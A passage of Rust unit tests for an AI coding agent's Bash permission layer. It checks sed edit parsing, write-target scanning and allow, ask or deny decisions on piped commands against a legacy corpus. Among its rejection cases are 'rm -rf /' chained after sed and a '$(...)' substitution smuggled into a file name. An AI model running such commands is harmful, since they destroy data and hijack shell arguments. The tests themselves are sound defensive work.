    /// of the edit path.
    #[test]
    fn sed_edit_parser_keeps_only_single_expression_in_place_edits() {
        for command in [
            "sed -i 's/a/b/' f",
            "sed -i.bak 's/a/b/' f",
            "sed -i .bak 's/a/b/' f",
            "sed -i '' 's/a/b/' f",
            "sed -ir 's/a/b/' f",
            "sed --in-place 's/a/b/' f",
            "sed --in-place -e 's/a/b/' f",
            "sed --expression=s/a/b/ -i f",
            "sed -i -e 's/a/b/' f",
            "sed -e 's/a/b/' -i f",
            "sed -E -i 's/(a)/\\1/' f",
            "sed -i 's/a/b/2g' f",
            "sed -i 's/\\//x/' f",
            "sed -i 's/a\\/b/c\\/d/' f",
            "sed -i 's/a/b/' ./f",
            "sed -i 's/a/b/' ../f",
            "sed -i 's/a/b/' 'f g'",
            "sed -i 's/a/b/' 'C:\\Program Files\\x.txt'",
            "sed -i 's/a/b/' $'f'",
            "sed -i 's/a/b/' $'f g.txt'",
        ] {
            let info = parse_sed_edit_command(command)
                .unwrap_or_else(|| panic!("{command:?} must parse as an edit"));
            assert!(is_sed_in_place_edit(command), "{command:?}");
            assert!(!info.file_path.is_empty(), "{command:?}");
        }

        let windows = parse_sed_edit_command("sed -i \"s/a/b/\" \"C:\\Program Files\\x.txt\"")
            .expect("a quoted Windows path is a single file");
        assert_eq!(windows.file_path, "C:\\Program Files\\x.txt");

        for command in [
            "sed 's/a/b/' f",
            "sed -n '1p' f",
            "sed -r 's/a/b/' f",
            "sed -i 's/a/b' f",
            "sed -i 's|a|b|' f",
            "sed -i 'y/ab/cd/' f",
            "sed -i 's/a/b/x' f",
            "sed -i 's/a/b/g; d' f",
            "sed -i 's/a/b/' *.txt",
            "sed -i 's/a/b/' f g",
            "sed -i 's/a/b/' f extra",
            "sed -i 's/a/b/' -- -f",
            "sed -i -- 's/a/b/' f",
            "sed -i -e's/a/b/' f",
            "sed -e",
            "sed -i -e",
            "sed -i -e 's/a/b/' -e 's/c/d/' f",
            "sed --expression=s/a/b/ --expression=s/c/d/ -i f",
            "sed -i 's/a/b/' f; rm -rf /",
            "sed -i 's/a/b/' f && rm -rf /",
            "sed -i 's/a/b/' f | cat",
            "sed -i 's/a/b/' f > out",
            "sed -i 's/a/b/' f$(echo x)",
            "sed -i 's/a/b/' $f",
            "sudo sed -i 's/a/b/' f",
            "SED -i 's/a/b/' f",
            "sed-i 's/a/b/' f",
        ] {
            assert!(
                parse_sed_edit_command(command).is_none(),
                "{command:?} must not parse as an edit"
            );
            assert!(!is_sed_in_place_edit(command), "{command:?}");
        }
    }

    /// The edit parser feeds the pre-execution write-target scan, which is the
    /// path that records a checkpoint before a shell command rewrites a file;
    /// non-editing sed and compounds contribute no target.
    #[test]
    fn sed_edit_target_reaches_the_shell_write_scan() {
        use crate::tools::shell_mutations::{ShellDialect, scan};

        let edit = scan(ShellDialect::Bash, "sed -i 's/a/b/' src/lib.rs");
        assert_eq!(edit.targets, vec!["src/lib.rs".to_owned()]);

        let windows = scan(
            ShellDialect::Bash,
            "sed -i 's/a/b/' 'C:\\Program Files\\x.txt'",
        );
        assert_eq!(windows.targets, vec!["C:\\Program Files\\x.txt".to_owned()]);

        for command in [
            "sed -n '1p' src/lib.rs",
            "sed 's/a/b/' src/lib.rs",
            "sed -i 's/a/b/' *.txt",
            "sed -i 's/a/b/' a.rs b.rs",
            "sed -i 's/a/b/' a.rs | cat",
        ] {
            assert!(
                scan(ShellDialect::Bash, command).targets.is_empty(),
                "{command:?} must not claim a write target"
            );
        }
    }

    #[test]
    fn apply_sed_substitution_matches_the_legacy_corpus() {
        let rows = semantics_rows("apply");
        for row in &rows {
            let content = row[1][0].as_str().unwrap();
            let expression = row[1][1].as_str().unwrap();
            let expected = &row[1][2];
            let command = format!("sed -i '{expression}' f");
            let applied = match parse_sed_edit_command(&command) {
                Some(info) => serde_json::Value::String(apply_sed_substitution(content, &info)),
                None => serde_json::Value::String("PARSE-NULL".to_string()),
            };
            assert_eq!(
                &applied, expected,
                "content {content:?} expression {expression:?}"
            );
        }
        assert_eq!(rows.len(), 52, "apply corpus size");
    }

    #[test]
    fn sed_validation_matches_the_legacy_corpus() {
        let rows = semantics_rows("sedValidate");
        for row in &rows {
            let command = row[1][0].as_str().unwrap();
            let expected = &row[1][1];
            assert_eq!(
                serde_json::Value::Bool(sed_command_is_allowed_by_allowlist(command, false)),
                expected["allowRead"],
                "allowRead {command:?}"
            );
            assert_eq!(
                serde_json::Value::Bool(sed_command_is_allowed_by_allowlist(command, true)),
                expected["allowWrite"],
                "allowWrite {command:?}"
            );
            let expressions = match extract_sed_expressions(command) {
                Ok(expressions) => serde_json::to_value(expressions).unwrap(),
                Err(message) => serde_json::json!({ "throw": message }),
            };
            assert_eq!(expressions, expected["exprs"], "exprs {command:?}");
            assert_eq!(
                serde_json::Value::Bool(has_file_args(command)),
                expected["fileArgs"],
                "fileArgs {command:?}"
            );
        }
        assert_eq!(rows.len(), 60, "sedValidate corpus size");
    }

    #[test]
    fn sed_constraints_match_the_legacy_corpus() {
        let rows = semantics_rows("sedConstraints");
        for row in &rows {
            let command = row[1][0].as_str().unwrap();
            let mode = mode_of(row[1][1].as_str().unwrap());
            let expected = &row[1][2];
            let segments = split_command_deprecated(command);
            let actual = serde_json::to_value(check_sed_constraints(&segments, mode)).unwrap();
            assert_eq!(&actual, expected, "input {command:?}");
        }
        assert_eq!(rows.len(), 9, "sedConstraints corpus size");
    }

    #[test]
    fn print_helpers_match_the_legacy_corpus() {
        let mut count = 0;
        for row in semantics_rows("isPrint") {
            let command = row[1][0].as_str().unwrap();
            assert_eq!(
                serde_json::Value::Bool(is_print_command(command)),
                row[1][1],
                "isPrint {command:?}"
            );
            count += 1;
        }
        assert_eq!(count, 10);
        let mut count = 0;
        for row in semantics_rows("linePrinting") {
            let expressions: Vec<String> = serde_json::from_value(row[1][0].clone()).unwrap();
            let command = row[1][1].as_str().unwrap();
            assert_eq!(
                serde_json::Value::Bool(is_line_printing_command(command, &expressions)),
                row[1][2],
                "linePrinting {command:?}"
            );
            count += 1;
        }
        assert_eq!(count, 6);
    }

    #[test]
    fn destructive_warnings_match_the_legacy_corpus() {
        let rows = semantics_rows("destructive");
        for row in &rows {
            let command = row[1][0].as_str().unwrap();
            let actual = match get_destructive_command_warning(command) {
                Some(warning) => serde_json::Value::String(warning),
                None => serde_json::Value::Null,
            };
            assert_eq!(&actual, &row[1][1], "input {command:?}");
        }
        assert_eq!(rows.len(), 45, "destructive corpus size");
    }

    #[test]
    fn exit_code_semantics_match_the_legacy_corpus() {
        let rows = semantics_rows("interpret");
        for row in &rows {
            let command = row[1][0].as_str().unwrap();
            let exit_code = row[1][1].as_i64().unwrap();
            let actual =
                serde_json::to_value(interpret_command_result(command, exit_code, "out", "err"))
                    .unwrap();
            assert_eq!(&actual, &row[1][2], "input {command:?}");
        }
        assert_eq!(rows.len(), 20, "interpret corpus size");
    }

    #[test]
    fn mode_validation_matches_the_legacy_corpus() {
        let mut mode_count = 0;
        for row in semantics_rows("mode") {
            let command = row[1][0].as_str().unwrap();
            let mode = mode_of(row[1][1].as_str().unwrap());
            let input = BashInput::from_command(command);
            let actual = serde_json::to_value(check_permission_mode(&input, mode)).unwrap();
            assert_eq!(&actual, &row[1][2], "input {command:?} mode {}", row[1][1]);
            mode_count += 1;
        }
        assert_eq!(mode_count, 74, "mode corpus size");
        let mut allowed_count = 0;
        for row in semantics_rows("autoAllowed") {
            let mode = mode_of(row[1][0].as_str().unwrap());
            let expected = &row[1][1];
            let actual = serde_json::to_value(get_auto_allowed_commands(mode)).unwrap();
            assert_eq!(&actual, expected);
            allowed_count += 1;
        }
        assert_eq!(allowed_count, 2, "autoAllowed corpus size");
    }

    /// Differential corpus captured from the legacy TypeScript tree under bun:
    /// `bashCommandHelpers` / `commands.ts` helpers on the regex-parser path.
    const CORPUS_OPERATORS: &str = r##"
["parserKind",["regex"]]
["unsafeCompound",["ls",false]]
["pipeSegments",["ls",["ls"]]]
["splitCommand",["ls",["ls"]]]
["operators",["ls",{"behavior":"passthrough","message":"No pipes found in command"}]]
["unsafeCompound",["ls | grep x",false]]
["pipeSegments",["ls | grep x",["ls","grep x"]]]
["splitCommand",["ls | grep x",["ls","grep x"]]]
["operators",["ls | grep x",{"behavior":"ask","message":"This Bash command contains multiple operations. The following parts require approval: ls, grep x","decisionReason":{"type":"subcommandResults","reasons":{"map":[["ls",{"behavior":"ask","message":"ask: ls","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ls"}],"behavior":"allow","destination":"localSettings"}]}],["grep x",{"behavior":"ask","message":"ask: grep x","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"grep x"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ls"}],"behavior":"allow","destination":"localSettings"},{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"grep x"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["ls | ls",false]]
["pipeSegments",["ls | ls",["ls","ls"]]]
["splitCommand",["ls | ls",["ls","ls"]]]
["operators",["ls | ls",{"behavior":"ask","message":"This Bash command contains multiple operations. The following part requires approval: ls","decisionReason":{"type":"subcommandResults","reasons":{"map":[["ls",{"behavior":"ask","message":"ask: ls","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ls"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ls"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["ls | ls | ls",false]]
["pipeSegments",["ls | ls | ls",["ls","ls","ls"]]]
["splitCommand",["ls | ls | ls",["ls","ls","ls"]]]
["operators",["ls | ls | ls",{"behavior":"ask","message":"This Bash command contains multiple operations. The following part requires approval: ls","decisionReason":{"type":"subcommandResults","reasons":{"map":[["ls",{"behavior":"ask","message":"ask: ls","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ls"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ls"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["allow-one | ask-two",false]]
["pipeSegments",["allow-one | ask-two",["allow-one","ask-two"]]]
["splitCommand",["allow-one | ask-two",["allow-one","ask-two"]]]
["operators",["allow-one | ask-two",{"behavior":"ask","message":"This Bash command contains multiple operations. The following part requires approval: ask-two","decisionReason":{"type":"subcommandResults","reasons":{"map":[["allow-one",{"behavior":"allow","updatedInput":{"command":"allow-one"},"decisionReason":{"type":"other","reason":"stub allow"}}],["ask-two",{"behavior":"ask","message":"ask: ask-two","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-two"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-two"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["allow-one | allow-two",false]]
["pipeSegments",["allow-one | allow-two",["allow-one","allow-two"]]]
["splitCommand",["allow-one | allow-two",["allow-one","allow-two"]]]
["operators",["allow-one | allow-two",{"behavior":"allow","updatedInput":{"command":"allow-one | allow-two"},"decisionReason":{"type":"subcommandResults","reasons":{"map":[["allow-one",{"behavior":"allow","updatedInput":{"command":"allow-one"},"decisionReason":{"type":"other","reason":"stub allow"}}],["allow-two",{"behavior":"allow","updatedInput":{"command":"allow-two"},"decisionReason":{"type":"other","reason":"stub allow"}}]]}}}]]
["unsafeCompound",["ask-one | ask-two",false]]
["pipeSegments",["ask-one | ask-two",["ask-one","ask-two"]]]
["splitCommand",["ask-one | ask-two",["ask-one","ask-two"]]]
["operators",["ask-one | ask-two",{"behavior":"ask","message":"This Bash command contains multiple operations. The following parts require approval: ask-one, ask-two","decisionReason":{"type":"subcommandResults","reasons":{"map":[["ask-one",{"behavior":"ask","message":"ask: ask-one","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-one"}],"behavior":"allow","destination":"localSettings"}]}],["ask-two",{"behavior":"ask","message":"ask: ask-two","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-two"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-one"}],"behavior":"allow","destination":"localSettings"},{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-two"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["deny-one | allow-two",false]]
["pipeSegments",["deny-one | allow-two",["deny-one","allow-two"]]]
["splitCommand",["deny-one | allow-two",["deny-one","allow-two"]]]
["operators",["deny-one | allow-two",{"behavior":"deny","message":"denied: deny-one","decisionReason":{"type":"subcommandResults","reasons":{"map":[["deny-one",{"behavior":"deny","message":"denied: deny-one","decisionReason":{"type":"other","reason":"stub deny"}}],["allow-two",{"behavior":"allow","updatedInput":{"command":"allow-two"},"decisionReason":{"type":"other","reason":"stub allow"}}]]}}}]]
["unsafeCompound",["allow-one | deny-two | ask-three",false]]
["pipeSegments",["allow-one | deny-two | ask-three",["allow-one","deny-two","ask-three"]]]
["splitCommand",["allow-one | deny-two | ask-three",["allow-one","deny-two","ask-three"]]]
["operators",["allow-one | deny-two | ask-three",{"behavior":"deny","message":"denied: deny-two","decisionReason":{"type":"subcommandResults","reasons":{"map":[["allow-one",{"behavior":"allow","updatedInput":{"command":"allow-one"},"decisionReason":{"type":"other","reason":"stub allow"}}],["deny-two",{"behavior":"deny","message":"denied: deny-two","decisionReason":{"type":"other","reason":"stub deny"}}],["ask-three",{"behavior":"ask","message":"ask: ask-three","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-three"}],"behavior":"allow","destination":"localSettings"}]}]]}}}]]
["unsafeCompound",["deny-one | deny-two",false]]
["pipeSegments",["deny-one | deny-two",["deny-one","deny-two"]]]
["splitCommand",["deny-one | deny-two",["deny-one","deny-two"]]]
["operators",["deny-one | deny-two",{"behavior":"deny","message":"denied: deny-one","decisionReason":{"type":"subcommandResults","reasons":{"map":[["deny-one",{"behavior":"deny","message":"denied: deny-one","decisionReason":{"type":"other","reason":"stub deny"}}],["deny-two",{"behavior":"deny","message":"denied: deny-two","decisionReason":{"type":"other","reason":"stub deny"}}]]}}}]]
["unsafeCompound",["cd sub | git status",false]]
["pipeSegments",["cd sub | git status",["cd sub","git status"]]]
["splitCommand",["cd sub | git status",["cd sub","git status"]]]
["operators",["cd sub | git status",{"behavior":"ask","decisionReason":{"type":"other","reason":"Compound commands with cd and git require approval to prevent bare repository attacks"},"message":"Compound commands with cd and git require approval to prevent bare repository attacks"}]]
["unsafeCompound",["cd sub && echo | git status",false]]
["pipeSegments",["cd sub && echo | git status",["cd sub && echo","git status"]]]
["splitCommand",["cd sub && echo | git status",["cd sub","echo","git status"]]]
["operators",["cd sub && echo | git status",{"behavior":"ask","decisionReason":{"type":"other","reason":"Compound commands with cd and git require approval to prevent bare repository attacks"},"message":"Compound commands with cd and git require approval to prevent bare repository attacks"}]]
["unsafeCompound",["cd a | cd b | echo x",false]]
["pipeSegments",["cd a | cd b | echo x",["cd a","cd b","echo x"]]]
["splitCommand",["cd a | cd b | echo x",["cd a","cd b","echo x"]]]
["operators",["cd a | cd b | echo x",{"behavior":"ask","decisionReason":{"type":"other","reason":"Multiple directory changes in one command require approval for clarity"},"message":"Multiple directory changes in one command require approval for clarity"}]]
["unsafeCompound",["echo x | cd sub | git status",false]]
["pipeSegments",["echo x | cd sub | git status",["echo x","cd sub","git status"]]]
["splitCommand",["echo x | cd sub | git status",["echo x","cd sub","git status"]]]
["operators",["echo x | cd sub | git status",{"behavior":"ask","decisionReason":{"type":"other","reason":"Compound commands with cd and git require approval to prevent bare repository attacks"},"message":"Compound commands with cd and git require approval to prevent bare repository attacks"}]]
["unsafeCompound",["if-then | else-thing",false]]
["pipeSegments",["if-then | else-thing",["if-then","else-thing"]]]
["splitCommand",["if-then | else-thing",["if-then","else-thing"]]]
["operators",["if-then | else-thing",{"behavior":"ask","message":"This Bash command contains multiple operations. The following parts require approval: if-then, else-thing","decisionReason":{"type":"subcommandResults","reasons":{"map":[["if-then",{"behavior":"ask","message":"ask: if-then","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"if-then"}],"behavior":"allow","destination":"localSettings"}]}],["else-thing",{"behavior":"ask","message":"ask: else-thing","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"else-thing"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"if-then"}],"behavior":"allow","destination":"localSettings"},{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"else-thing"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["ask-one | ask-one",false]]
["pipeSegments",["ask-one | ask-one",["ask-one","ask-one"]]]
["splitCommand",["ask-one | ask-one",["ask-one","ask-one"]]]
["operators",["ask-one | ask-one",{"behavior":"ask","message":"This Bash command contains multiple operations. The following part requires approval: ask-one","decisionReason":{"type":"subcommandResults","reasons":{"map":[["ask-one",{"behavior":"ask","message":"ask: ask-one","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-one"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-one"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["allow-one | ask-two | allow-three",false]]
["pipeSegments",["allow-one | ask-two | allow-three",["allow-one","ask-two","allow-three"]]]
["splitCommand",["allow-one | ask-two | allow-three",["allow-one","ask-two","allow-three"]]]
["operators",["allow-one | ask-two | allow-three",{"behavior":"ask","message":"This Bash command contains multiple operations. The following part requires approval: ask-two","decisionReason":{"type":"subcommandResults","reasons":{"map":[["allow-one",{"behavior":"allow","updatedInput":{"command":"allow-one"},"decisionReason":{"type":"other","reason":"stub allow"}}],["ask-two",{"behavior":"ask","message":"ask: ask-two","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-two"}],"behavior":"allow","destination":"localSettings"}]}],["allow-three",{"behavior":"allow","updatedInput":{"command":"allow-three"},"decisionReason":{"type":"other","reason":"stub allow"}}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"ask-two"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["SED x | sed -n 1p f",false]]
["pipeSegments",["SED x | sed -n 1p f",["SED x","sed -n 1p f"]]]
["splitCommand",["SED x | sed -n 1p f",["SED x","sed -n 1p f"]]]
["operators",["SED x | sed -n 1p f",{"behavior":"ask","message":"This Bash command contains multiple operations. The following parts require approval: SED x, sed -n 1p f","decisionReason":{"type":"subcommandResults","reasons":{"map":[["SED x",{"behavior":"ask","message":"ask: SED x","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"SED x"}],"behavior":"allow","destination":"localSettings"}]}],["sed -n 1p f",{"behavior":"ask","message":"ask: sed -n 1p f","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"sed -n 1p f"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"SED x"}],"behavior":"allow","destination":"localSettings"},{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"sed -n 1p f"}],"behavior":"allow","destination":"localSettings"}]}]]
["unsafeCompound",["sed -n 1p f | sed -i s/a/b/ f",false]]
["pipeSegments",["sed -n 1p f | sed -i s/a/b/ f",["sed -n 1p f","sed -i s/a/b/ f"]]]
["splitCommand",["sed -n 1p f | sed -i s/a/b/ f",["sed -n 1p f","sed -i s/a/b/ f"]]]
["operators",["sed -n 1p f | sed -i s/a/b/ f",{"behavior":"ask","message":"This Bash command contains multiple operations. The following parts require approval: sed -n 1p f, sed -i s/a/b/ f","decisionReason":{"type":"subcommandResults","reasons":{"map":[["sed -n 1p f",{"behavior":"ask","message":"ask: sed -n 1p f","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"sed -n 1p f"}],"behavior":"allow","destination":"localSettings"}]}],["sed -i s/a/b/ f",{"behavior":"ask","message":"ask: sed -i s/a/b/ f","decisionReason":{"type":"other","reason":"stub ask"},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"sed -i s/a/b/ f"}],"behavior":"allow","destination":"localSettings"}]}]]}},"suggestions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"sed -n 1p f"}],"behavior":"allow","destination":"localSettings"},{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"sed -i s/a/b/ f"}],"behavior":"allow","destination":"localSettings"}]}]]
"##;

    /// The legacy probe serializes `Map<string, PermissionResult>` as
    /// `{"map": [[cmd, result], ...]}`; this port keeps an ordered `Vec`, which
    /// serializes as the same array without the wrapper.
    fn unwrap_map_wrappers(value: &serde_json::Value) -> serde_json::Value {
        match value {
            serde_json::Value::Object(map) => {
                if map.len() == 1
                    && let Some(serde_json::Value::Array(entries)) = map.get("map")
                {
                    return serde_json::Value::Array(
                        entries.iter().map(unwrap_map_wrappers).collect(),
                    );
                }
                serde_json::Value::Object(
                    map.iter()
                        .map(|(key, value)| (key.clone(), unwrap_map_wrappers(value)))
                        .collect(),
                )
            }
            serde_json::Value::Array(items) => {
                serde_json::Value::Array(items.iter().map(unwrap_map_wrappers).collect())
            }
            other => other.clone(),
        }
    }

    #[test]
    fn command_helpers_match_the_legacy_corpus() {
        // Stubs identical to the probe: the real checkers live in
        // bashPermissions.ts and the permission callback is injected.
        let is_cd = |command: &str| {
            command == "cd"
                || command.starts_with("cd ")
                || command.starts_with("pushd ")
                || command.starts_with("popd ")
        };
        let is_git = |command: &str| command == "git" || command.starts_with("git ");
        let checkers = CommandIdentityCheckers {
            is_normalized_cd_command: &is_cd,
            is_normalized_git_command: &is_git,
        };
        // The corpus inputs contain no `>`, so the legacy display-stripping
        // step is the identity for every row.
        let strip_for_display = |command: &str| command.to_string();
        let mut counts = [0usize; 4];
        for line in CORPUS_OPERATORS.lines() {
            if line.is_empty() {
                continue;
            }
            let row: Vec<serde_json::Value> = serde_json::from_str(line).unwrap();
            match row[0].as_str().unwrap() {
                "parserKind" => assert_eq!(row[1][0].as_str().unwrap(), "regex"),
                "unsafeCompound" => {
                    let command = row[1][0].as_str().unwrap();
                    assert_eq!(
                        serde_json::Value::Bool(is_unsafe_compound_command_deprecated(command)),
                        row[1][1],
                        "unsafeCompound {command:?}"
                    );
                    counts[0] += 1;
                }
                "pipeSegments" => {
                    let command = row[1][0].as_str().unwrap();
                    assert_eq!(
                        serde_json::to_value(regex_pipe_segments(command)).unwrap(),
                        row[1][1],
                        "pipeSegments {command:?}"
                    );
                    counts[1] += 1;
                }
                "splitCommand" => {
                    let command = row[1][0].as_str().unwrap();
                    assert_eq!(
                        serde_json::to_value(split_command_deprecated(command)).unwrap(),
                        row[1][1],
                        "splitCommand {command:?}"
                    );
                    counts[2] += 1;
                }
                "operators" => {
                    let command = row[1][0].as_str().unwrap();
                    let expected = unwrap_map_wrappers(&row[1][1]);
                    let input = BashInput::from_command(command);
                    let view = ParsedCommandView {
                        pipe_segments: regex_pipe_segments(command),
                        tree_sitter_compound: None,
                    };
                    let mut has_permission = |segment: &BashInput| -> PermissionResult {
                        let command = segment.command.clone();
                        if command.starts_with("allow") {
                            PermissionResult {
                                behavior: PermissionBehavior::Allow,
                                message: None,
                                decision_reason: Some(PermissionDecisionReason::Other {
                                    reason: "stub allow".to_string(),
                                }),
                                suggestions: None,
                                updated_input: Some(segment.clone()),
                                blocked_path: None,
                            }
                        } else if command.starts_with("deny") {
                            PermissionResult {
                                behavior: PermissionBehavior::Deny,
                                message: Some(format!("denied: {command}")),
                                decision_reason: Some(PermissionDecisionReason::Other {
                                    reason: "stub deny".to_string(),
                                }),
                                suggestions: None,
                                updated_input: None,
                                blocked_path: None,
                            }
                        } else {
                            PermissionResult {
                                behavior: PermissionBehavior::Ask,
                                message: Some(format!("ask: {command}")),
                                decision_reason: Some(PermissionDecisionReason::Other {
                                    reason: "stub ask".to_string(),
                                }),
                                suggestions: Some(vec![serde_json::json!({
                                    "type": "addRules",
                                    "rules": [{"toolName": "Bash", "ruleContent": command}],
                                    "behavior": "allow",
                                    "destination": "localSettings"
                                })]),
                                updated_input: None,
                                blocked_path: None,
                            }
                        }
                    };
                    let actual = serde_json::to_value(check_command_operator_permissions(
                        &input,
                        Some(&view),
                        None,
                        &mut has_permission,
                        &checkers,
                        &strip_for_display,
                    ))
                    .unwrap();
                    assert_eq!(actual, expected, "operators {command:?}");
                    counts[3] += 1;
                }
                other => panic!("unknown corpus kind {other}"),
            }
        }
        assert_eq!(counts, [19, 19, 19, 19], "operator corpus size");
    }

    #[test]
    fn permission_request_message_renders_every_reason_shape() {
        let identity = |command: &str| command.to_string();
        let none = create_permission_request_message("Bash", None, &identity);
        assert_eq!(
            none,
            "Claude requested permissions to use Bash, but you haven't granted it yet."
        );
        let other = PermissionDecisionReason::Other {
            reason: "because".to_string(),
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&other), &identity),
            "because"
        );
        let hook = PermissionDecisionReason::Hook {
            hook_name: "h".to_string(),
            hook_source: None,
            reason: None,
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&hook), &identity),
            "Hook 'h' requires approval for this Bash command"
        );
        let hook_with_reason = PermissionDecisionReason::Hook {
            hook_name: "h".to_string(),
            hook_source: None,
            reason: Some("why".to_string()),
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&hook_with_reason), &identity),
            "Hook 'h' blocked this action: why"
        );
        let rule = PermissionDecisionReason::Rule {
            rule: PermissionRule {
                source: "userSettings".to_string(),
                rule_behavior: "allow".to_string(),
                rule_value: PermissionRuleValue {
                    tool_name: "Bash".to_string(),
                    rule_content: Some("echo (x)".to_string()),
                },
            },
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&rule), &identity),
            "Permission rule 'Bash(echo \\(x\\))' from user settings requires approval for this Bash command"
        );
        let mode = PermissionDecisionReason::Mode {
            mode: "acceptEdits".to_string(),
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&mode), &identity),
            "Current permission mode (Accept edits) requires approval for this Bash command"
        );
        let sandbox = PermissionDecisionReason::SandboxOverride {
            reason: "excludedCommand".to_string(),
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&sandbox), &identity),
            "Run outside of the sandbox"
        );
        let working = PermissionDecisionReason::WorkingDir {
            reason: "cwd".to_string(),
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&working), &identity),
            "cwd"
        );
        let agent = PermissionDecisionReason::AsyncAgent {
            reason: "later".to_string(),
        };
        assert_eq!(
            create_permission_request_message("Bash", Some(&agent), &identity),
            "later"
        );
        let empty_results = PermissionDecisionReason::SubcommandResults { reasons: vec![] };
        assert_eq!(
            create_permission_request_message("Bash", Some(&empty_results), &identity),
            "This Bash command contains multiple operations that require approval"
        );
    }

    #[test]
    fn operator_checker_handles_unparsed_and_compound_inputs() {
        let is_cd = |_: &str| false;
        let is_git = |_: &str| false;
        let checkers = CommandIdentityCheckers {
            is_normalized_cd_command: &is_cd,
            is_normalized_git_command: &is_git,
        };
        let identity = |command: &str| command.to_string();
        let mut has_permission = |_: &BashInput| PermissionResult::passthrough("stub");

        let unparsed = check_command_operator_permissions(
            &BashInput::from_command("echo x"),
            None,
            None,
            &mut has_permission,
            &checkers,
            &identity,
        );
        assert_eq!(
            unparsed,
            PermissionResult::passthrough("Failed to parse command")
        );

        let single = ParsedCommandView {
            pipe_segments: vec!["echo x".to_string()],
            tree_sitter_compound: None,
        };
        assert_eq!(
            check_command_operator_permissions(
                &BashInput::from_command("echo x"),
                Some(&single),
                None,
                &mut has_permission,
                &checkers,
                &identity,
            ),
            PermissionResult::passthrough("No pipes found in command")
        );

        let compound = ParsedCommandView {
            pipe_segments: vec!["echo x".to_string(), "ls".to_string()],
            tree_sitter_compound: Some(CompoundStructure {
                has_subshell: true,
                has_command_group: false,
            }),
        };
        let default_ask = check_command_operator_permissions(
            &BashInput::from_command("echo $(x) | ls"),
            Some(&compound),
            None,
            &mut has_permission,
            &checkers,
            &identity,
        );
        assert_eq!(
            default_ask,
            PermissionResult::ask_with_reason(
                "This command uses shell operators that require approval for safety",
                PermissionDecisionReason::Other {
                    reason: "This command uses shell operators that require approval for safety"
                        .to_string(),
                },
            )
        );
        let custom_ask = check_command_operator_permissions(
            &BashInput::from_command("echo $(x) | ls"),
            Some(&compound),
            Some("custom safety note"),
            &mut has_permission,
            &checkers,
            &identity,
        );
        assert_eq!(custom_ask.message.as_deref(), Some("custom safety note"));
    }

    #[test]
    fn segment_redirection_stripping_only_runs_for_redirected_segments() {
        let is_cd = |_: &str| false;
        let is_git = |_: &str| false;
        let checkers = CommandIdentityCheckers {
